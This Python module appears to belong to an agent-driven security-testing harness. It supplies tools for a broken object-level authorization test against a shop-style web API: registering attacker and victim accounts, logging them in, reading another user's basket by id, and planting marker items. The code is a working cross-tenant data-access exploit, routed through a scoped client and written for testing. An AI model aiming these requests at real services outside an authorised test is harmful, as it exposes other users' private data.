"""Exploit tools for the Identity/SaaSLogic BOLA slice.

Every tool routes HTTP through the ScopedClient (the proxy seam). Tools are the
deterministic actions an agent composes; the agent decides *which* to call and how
to interpret results, the oracle decides whether the result proves a vuln.
"""
from __future__ import annotations

import secrets
from dataclasses import dataclass
from typing import Optional

from .httpc import Exchange, ScopedClient


@dataclass
class Session:
    email: str
    token: str
    basket_id: int
    user_id: Optional[int] = None


async def register(client: ScopedClient, email: str, password: str) -> int:
    body = {
        "email": email, "password": password, "passwordRepeat": password,
        "securityQuestion": {"id": 1}, "securityAnswer": "slice",
    }
    r, _ = await client.post("/api/Users", json=body)
    if r.status_code not in (200, 201):
        raise RuntimeError(f"register failed for {email}: HTTP {r.status_code} {r.text[:200]}")
    raw_data = _json_or_empty(r).get("data")
    d = raw_data if isinstance(raw_data, dict) else {}
    return d.get("id", -1)


async def login(client: ScopedClient, email: str, password: str) -> tuple[Session, Exchange]:
    r, ex = await client.post("/rest/user/login", json={"email": email, "password": password})
    if r.status_code != 200:
        raise RuntimeError(f"login failed for {email}: HTTP {r.status_code} {r.text[:200]}")
    auth = _json_or_empty(r).get("authentication")
    if not isinstance(auth, dict) or not auth.get("token") or auth.get("bid") is None:
        raise RuntimeError(f"login failed for {email}: HTTP 200 but no usable session in body")
    return Session(email=email, token=auth["token"], basket_id=int(auth["bid"])), ex


async def establish_two_sessions(client: ScopedClient, password: str = "Sl1ce!Pass123") -> tuple[Session, Session]:
    """Register + log in two independent tenants (attacker A and victim B)."""
    stamp = secrets.token_hex(6)
    ea, eb = f"rts_a_{stamp}@slice.local", f"rts_b_{stamp}@slice.local"
    uid_a = await register(client, ea, password)
    uid_b = await register(client, eb, password)
    sa, _ = await login(client, ea, password)
    sb, _ = await login(client, eb, password)
    sa.user_id, sb.user_id = uid_a, uid_b
    return sa, sb


def _json_or_empty(r) -> dict:
    """Parse a JSON body defensively. Accepts application/json and any *+json variant,
    case-insensitively; returns {} on a non-JSON or unparseable body so the oracle sees
    'no owner' (→ inconclusive) rather than a crash or a false signal."""
    if "json" not in r.headers.get("content-type", "").lower():
        return {}
    try:
        body = r.json()
    except Exception:  # noqa: BLE001
        return {}
    return body if isinstance(body, dict) else {}


async def read_basket(client: ScopedClient, actor: Session, basket_id: int) -> tuple[dict, Exchange]:
    """Read a basket by id using `actor`'s token. The core BOLA primitive."""
    r, ex = await client.get(f"/rest/basket/{basket_id}", headers={"Authorization": f"Bearer {actor.token}"})
    return {"status": r.status_code, "body": _json_or_empty(r)}, ex


async def add_basket_item(client: ScopedClient, actor: Session, product_id: int,
                          quantity: int) -> tuple[dict, Exchange]:
    """Add a product to `actor`'s basket. Used to plant a marker (an unusual quantity)
    whose later appearance in another tenant's read proves a cross-tenant data leak."""
    r, ex = await client.post(
        "/api/BasketItems",
        json={"BasketId": actor.basket_id, "ProductId": product_id, "quantity": quantity},
        headers={"Authorization": f"Bearer {actor.token}"},
    )
    return {"status": r.status_code, "body": _json_or_empty(r)}, ex
